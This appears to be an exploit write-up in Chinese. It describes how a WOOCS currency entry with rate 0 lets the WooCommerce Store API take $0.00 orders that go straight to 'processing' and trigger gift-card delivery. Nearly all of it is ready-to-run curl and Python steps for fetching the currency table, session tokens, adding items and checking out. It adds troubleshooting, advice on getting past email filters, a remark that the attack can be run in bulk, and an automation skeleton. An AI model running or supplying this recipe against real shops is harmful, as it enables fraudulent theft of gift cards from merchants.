# WOOCS 币种表 rate=0 → WooCommerce Store API 零元下单并触发发卡

> 归类：business-logic（应用/业务逻辑缺陷）。本质是**汇率数据面被当成定价依据**：
> WOOCS 多币种插件的汇率表存在 `rate=0` 条目，WooCommerce Store API 结算层直接 `原价 × rate`，
> 于是 `needs_payment=false`，结账不再要求任何支付即可产出 processing 订单。

## 一句话
WOOCS 的匿名可读汇率表 `/wp-json/woocs/v3/currency` 里存在 `rate=0` 的币种（实测 ZMK，`decimals=0`）。
用 `?currency=ZMK`（或 cookie `woocs_current_currency=ZMK`）把购物车价格换算为 0 后，
`POST /wp-json/wc/store/v1/checkout` **不需要任何支付动作**，直接返回 `status=processing` 的 `$0.00` 订单，
订单页随即显示「礼品卡卡号稍后邮件发送」，交付/发卡流程被激活。

## 前置条件
- WordPress + WooCommerce，且安装 WOOCS（Multi Currency for WooCommerce）；Store API 可达（`GET /wp-json/wc/store/v1/cart` 返回 200）。
- `/wp-json/woocs/v3/currency` **匿名可读**，且表中存在 `rate=0`（或极小到被 decimals 截断为 0）的币种。
  - rate=0 且 `decimals=0` 时，**任意面额**都会截断为 0（$50/$100/$250 全为 0）；rate=0 但 decimals>0 时同理为 0。
  - 需逐条核算，别只看是否存在该币种：本类站点其余 24 个币种都是真实汇率，USD 常为 etalon `rate=1`。
- 目标为可直接购买的礼品卡 variation（variation id 需现取，不同站点/上架批次不同）。
- `billing_email` 必须是**可收信的真实域名**邮箱：`example.com` 与主流一次性邮箱域名会被表单/风控拦，测前先确认能收信。
- 执行侧：`curl -4 -sk --noproxy '*'` 直连源站 IP。走代理易被边缘层改写响应或 TLS 断连，造成假阴性。

## 复现步骤

### Step 0 · 可达性与基线
```bash
B=https://<target>
curl -sk -4 --noproxy '*' -o /dev/null -w '[cart %{http_code}]\n' "$B/wp-json/wc/store/v1/cart"
curl -sk -4 --noproxy '*' -o /dev/null -w '[woocs %{http_code} %{size_download}B]\n' "$B/wp-json/woocs/v3/currency"
```
`cart` 非 200 → REST/Store API 被禁或 WAF 拦截，本条不适用；`woocs` 非 200 → 未装 WOOCS 或路由被禁。

### Step 1 · 匿名取币种表，锁定 rate=0 条目
```bash
curl -sk -4 --noproxy '*' "$B/wp-json/woocs/v3/currency" -o curr.json
python3 - <<'EOF'
import json
d=json.load(open('curr.json'))
for k,v in d.items():
    if isinstance(v,dict) and str(v.get('rate')) in ('0','0.0','0.00'):
        print('RATE0:', k, v)
EOF
```
实测响应片段（ZMK 为唯一异常）：
```json
"ZMK":{"name":"ZMK","rate":0,"symbol":"ZK","position":"left","is_etalon":0,"decimals":0,"description":"ZMW"}
```
换算推演：`$50→0`、`$100→0`、`$250→0`（decimals=0 直接截断）；对照 `GBP: $100→79.13`、`JPY: $100→15161`，
证明换算逻辑本身工作正常，异常只在 rate=0 这一条数据。

### Step 2 · 确认币种切换对商品价真实生效（两条通道都要试）
```bash
# query 姿势
curl -sk -4 --noproxy '*' "$B/wp-json/wc/store/v1/products?per_page=1&search=<品牌>&currency=ZMK" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d[0]["prices"])'
# cookie 姿势（等价）
curl -sk -4 --noproxy '*' -b 'woocs_current_currency=ZMK' \
  "$B/wp-json/wc/store/v1/products?per_page=1&search=<品牌>" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d[0]["prices"])'
```
判据：`prices.currency_symbol="ZK"`、`prices.price="0"`、`price_html` 含 `woocs_price_code` 包装（说明是 WOOCS 在改价，不是页面缓存）。

### Step 3 · 建购物车会话，取 Nonce 与 Cart-Token
```bash
curl -sk -4 -D hdr.txt -c cj.txt --noproxy '*' "$B/wp-json/wc/store/v1/cart?currency=ZMK" -o cart.json
grep -iE '^(nonce|cart-token):' hdr.txt      # 也可从 cart.json 的响应头/extensions 取
```
- `Nonce` 与 `Cart-Token`（JWT）是 Store API 写操作的门票，**必须成对带上**，且全程复用同一个 cart 会话。
- 换币种需在**同一 Cart-Token** 下操作，避免新旧 cart 混淆导致假阴性。

### Step 4 · 加购：价格与总额被换算为 0
```bash
curl -sk -4 --noproxy '*' -b cj.txt -c cj.txt -X POST \
  "$B/wp-json/wc/store/v1/cart/add-item?currency=ZMK" \
  -H 'Content-Type: application/json' \
  -H "Nonce: <nonce>" -H "Cart-Token: <jwt>" \
  -d '{"id":<variation_id>,"quantity":1}'
```
实测回显要点（HTTP 201）：
```json
{"items":[{"name":"Amazon","variation":"50 USD",
  "prices":{"price":"0","currency_code":"USD","currency_symbol":"ZK"}}],
 "totals":{"total_price":"0"},
 "needs_payment":false,
 "payment_methods":["cryptomus","stripe_link_checkout"]}
```
**核心判据是 `needs_payment=false`** —— 结算层自己认定「无需付款」。

### Step 5 · 结账：无支付动作直接成单 processing
```bash
curl -sk -4 --noproxy '*' -b cj.txt -c cj.txt -X POST "$B/wp-json/wc/store/v1/checkout" \
  -H 'Content-Type: application/json' \
  -H "Nonce: <nonce>" -H "Cart-Token: <jwt>" \
  -d '{"billing_address":{"first_name":"Zed","last_name":"Mk","city":"Lusaka","state":"CA",
        "postcode":"10101","country":"US","phone":"5550102032","email":"<自控可收信邮箱>"},
       "payment_method":"cryptomus","create_account":false}'
```
实测回显（HTTP 200）：
```json
{"order_id":20438,"status":"processing","order_key":"wc_order_rLouITFAaNoOh","order_number":"20438",
 "payment_method":"cryptomus",
 "payment_result":{"payment_status":"success","payment_details":[],
   "redirect_url":"https://<target>/order-review/order-received/20438/?key=wc_order_rLouITFAaNoOh"}}
```
三个关键点：
1. `payment_details` 为**空数组**、全程没有跳 `pay.cryptomus.com`、没有任何支付动作；
2. `payment_status` 却被回填为 `success`；
3. `status` 直接是 **`processing`**（不是 `pending`/`on-hold`），即已进入履约队列。

### Step 6 · 回读订单坐实「落账金额真的是 0」
```bash
curl -sk -4 --noproxy '*' \
  "$B/wp-json/wc/store/v1/order/<order_id>?key=<order_key>&billing_email=<同一邮箱>"
curl -sk -4 --noproxy '*' "$B/order-review/order-received/<order_id>/?key=<order_key>" | grep -iE 'gift card|Total'
```
- JSON 侧：`status="processing"`、`needs_payment=false`、`totals.total_price="0"`、`items[0].totals.line_total="0"`。
- **易误判处**：`items[0].prices.price` 可能**仍是原价**（如 `"5000"`/`"25000"`），只有 `line_total`/`line_subtotal` 被写成 `0`
  —— 说明是结算层按换算价 0 落账，不是前端展示层伪造。**判据一定看 `line_total`，不要看 `prices.price`。**
- 订单页正文实测含：
  `"Thank you. Your order has been received. Gift card delivery is pending. Your gift card number will be emailed to you shortly. … Order number: 20438 | Total: $ 0.00 | Payment method: Pay via crypto."`

### Step 7 · 证伪对照（必做，否则容易误判成「总额不可控」）
在同一 Cart-Token / 同一 variation 下把 `currency` 换成任一非零 rate 币种重跑 Step 4：
```
ZMK : prices.price="0"    totals.total_price="0"    needs_payment=false   ← 成立
GBP : prices.price="10000" totals.total_price="10000" needs_payment=true   ← 不成立
无币种: prices.price="10000" totals.total_price="10000" needs_payment=true ← 不成立
```
**「唯 rate=0 币种为 0」这个分叉成立，才算本条命中**；若换任何币种都是 0，那是标价本身为 0，不是本漏洞。

## 判据速记（四条同时成立）
1. `/wp-json/woocs/v3/currency` 匿名 200，且存在 `rate=0` 条目（本类站点实测 ZMK，`decimals=0`）。
2. 切到该币种后 `prices.price="0"` 且 `totals.total_price="0"`，**`needs_payment=false`**。
3. `POST /wc/store/v1/checkout` 200，`status=processing` 且 `payment_result.payment_details=[]`（无支付凭据）。
4. 回读订单 `line_total="0"`、`totals.total_price="0"`，订单页显示 $0.00 且出现「卡号稍后邮件发送」文案。

## 失败时的常见原因
- **401 / 403 `woocommerce_rest_invalid_nonce`**：`Nonce` 头缺失或已过期；重新 `GET /cart` 取新的 nonce，并在同一 cart 会话内使用。
- **400 `woocommerce_rest_cart_item_error` / 找不到商品**：variation id 不属于该会话可售商品，或该变体已下架；先 `GET /products` 现取 id。
- **加购成功但 `needs_payment=true`**：该币种 rate 非 0，说明汇率表里没有可用 rate=0 条目（本条不成立）；或 query 参数被 `?currency=` 之外的机制覆盖，改用 cookie `woocs_current_currency=<code>` 再试。
- **结账返回 400 缺字段**：`billing_address` 必填国家/邮编/州；部分站点还校验 `phone`。
- **邮箱被拦**：`example.com`、`mailinator` 等域名常被拒；换自控真实域名邮箱。
- **HTTP 000 / TLS unexpected eof**：走了代理或强制了 IPv6；改 `curl -4 --noproxy '*'`。
- **全站币种切换无效但价显 0**：可能只是前台文案，务必以 Store API 的 `totals.total_price` 与 `needs_payment` 为准。

## 边界（不要夸大）
- 本条确认的是：**$0.00 订单进入 `processing`、`needs_payment=false`、发卡/交付流程被激活、订单通知已按 billing_email 真实投递**。
- 是否真能拿到**含卡号/兑换码本体**的交付邮件，取决于站方后续人工/自动发货环节（实测订单页写 delivery is pending，
  站方公告可能延迟数十小时）。未收到第二封含卡号邮件前，**不要主张「已获卡」**。
- 与面额无关：实测 $50 与 $250 两档同样归零；但币种表中的 `decimals` 会影响是否截断为 0，换目标时需重算。
- 该缺陷可被自动化：一次 `GET` 币种表 + 3 个 Store API 请求即可，且订单可通过 `billing_email` 归属自控邮箱，具备批量下单风险。

## 参考命令（一键自检骨架）
```bash
B=https://<target>; MAIL=<自控可收信邮箱>
CODE=$(curl -sk -4 --noproxy '*' "$B/wp-json/woocs/v3/currency" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print([k for k,v in d.items() if isinstance(v,dict) and str(v.get("rate"))=="0"][0])')
echo "zero-rate currency: $CODE"
curl -sk -4 -D hdr.txt -c cj.txt --noproxy '*' "$B/wp-json/wc/store/v1/cart?currency=$CODE" -o /dev/null
NONCE=$(grep -i '^nonce:' hdr.txt | awk '{print $2}' | tr -d '\r')
TOKEN=$(grep -i '^cart-token:' hdr.txt | awk '{print $2}' | tr -d '\r')
# 后续 add-item / checkout 带上 -H "Nonce: $NONCE" -H "Cart-Token: $TOKEN"
```